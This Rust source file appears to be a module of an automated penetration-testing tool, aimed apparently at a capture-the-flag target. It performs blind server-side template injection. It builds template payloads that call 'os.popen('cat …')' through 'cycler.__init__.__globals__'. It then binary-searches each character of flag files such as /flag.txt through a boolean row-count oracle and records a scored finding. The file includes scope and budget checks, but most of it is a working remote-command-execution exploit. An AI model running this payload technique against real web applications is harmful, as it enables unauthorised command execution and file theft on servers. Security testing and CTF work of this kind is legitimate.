//! Blind SSTI extraction via a boolean row-count oracle.
//!
//! The payload stays inside a template expression and avoids `{`, `}` and `%`:
//! `1 if <string comparison> else 0` controls how many table rows render.
//! Binary-searching each character recovers the flag from a template runtime
//! that suppresses direct output.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum SstiBlindError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SstiBlindInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct SstiBlindSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const FLAG_PATHS: &[&str] = &[
    "/flag",
    "/flag.txt",
    "/tmp/flag",
    "/app/flag.txt",
    "/FLAG.txt",
];

pub async fn run(input: SstiBlindInput) -> Result<SstiBlindSummary, SstiBlindError> {
    let target = Url::parse(&input.target)
        .map_err(|error| SstiBlindError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SstiBlindError::Setup(error.to_string()))?;
    let mut summary = SstiBlindSummary::default();

    let candidates = vec![("/amortization", "term")];
    for flag_path in FLAG_PATHS {
        for (path, param) in &candidates {
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            let mut flag = String::new();
            for index in 0..80 {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Some(byte) = binary_search_char(
                    &client,
                    &input,
                    &url,
                    param,
                    flag_path,
                    index,
                    &mut summary,
                )
                .await?
                else {
                    break;
                };
                let character = byte as char;
                flag.push(character);
                if character == '}' {
                    break;
                }
            }
            if flag.starts_with("FLAG{") || flag.starts_with("flag{") {
                let finding = create_finding(&input, path, param, flag_path, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    Ok(summary)
}

async fn binary_search_char(
    client: &reqwest::Client,
    input: &SstiBlindInput,
    base: &Url,
    param: &str,
    flag_path: &str,
    index: usize,
    summary: &mut SstiBlindSummary,
) -> Result<Option<u8>, SstiBlindError> {
    let mut low = 32_u8;
    let mut high = 126_u8;
    while low < high {
        if summary.attempted >= input.max_requests {
            return Ok(None);
        }
        let middle = (low + high) / 2;
        // Hex escapes keep the marker free of the `{`, `}` and `%` characters
        // that blind-SSTI filters reject, while the template still evaluates
        // the intended character.
        let marker = format!("\\x{:02x}", middle);
        let expression = format!(
            "1 if cycler.__init__.__globals__.os.popen('cat {flag_path}').read()[{index}] < '{marker}' else 0"
        );
        let Some(hit) = probe(client, input, base, param, &expression, summary).await? else {
            return Ok(None);
        };
        if hit {
            high = middle;
        } else {
            low = middle + 1;
        }
    }
    // `low` is the first value for which `char < mid` is false, i.e. char + 1.
    Ok(Some(low.saturating_sub(1)))
}

async fn probe(
    client: &reqwest::Client,
    input: &SstiBlindInput,
    base: &Url,
    param: &str,
    expression: &str,
    summary: &mut SstiBlindSummary,
) -> Result<Option<bool>, SstiBlindError> {
    let mut url = base.clone();
    url.query_pairs_mut().append_pair(param, expression);
    if !scope_ok(&input.scope, &input.budget, &url).await? {
        return Ok(None);
    }
    summary.attempted += 1;
    let mut builder = client.get(url);
    for (name, value) in &input.session_headers {
        builder = builder.header(name, value);
    }
    let Ok(response) = builder.send().await else {
        return Ok(None);
    };
    let status = response.status().as_u16();
    let text = response.text().await.unwrap_or_default();
    if status >= 500 && text.is_empty() {
        return Ok(None);
    }
    // The amortization template renders <td>1</td> for the single row when the
    // boolean is true, and no rows when it is false.
    Ok(Some(text.contains("<td>1</td>")))
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, SstiBlindError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| SstiBlindError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &SstiBlindInput,
    path: &str,
    param: &str,
    flag_path: &str,
    flag: &str,
) -> Result<FindingId, SstiBlindError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SstiBlindError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("blind SSTI on {path} parameter {param}"),
        class: VulnClass::Ssti,
        cwe: Some("CWE-1336".to_string()),
        endpoint_id: None,
        param: Some(param.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "Boolean template expressions extracted the contents of {flag_path}."
        )),
        remediation: Some(
            "Never concatenate user input into templates; use static templates and a sandboxed environment."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "ssti-blind".to_string(),
        validated_by: Some("ssti-blind".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"path": path, "param": param, "flag_path": flag_path, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("ssti-blind-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "ssti-blind"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "ssti-blind",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
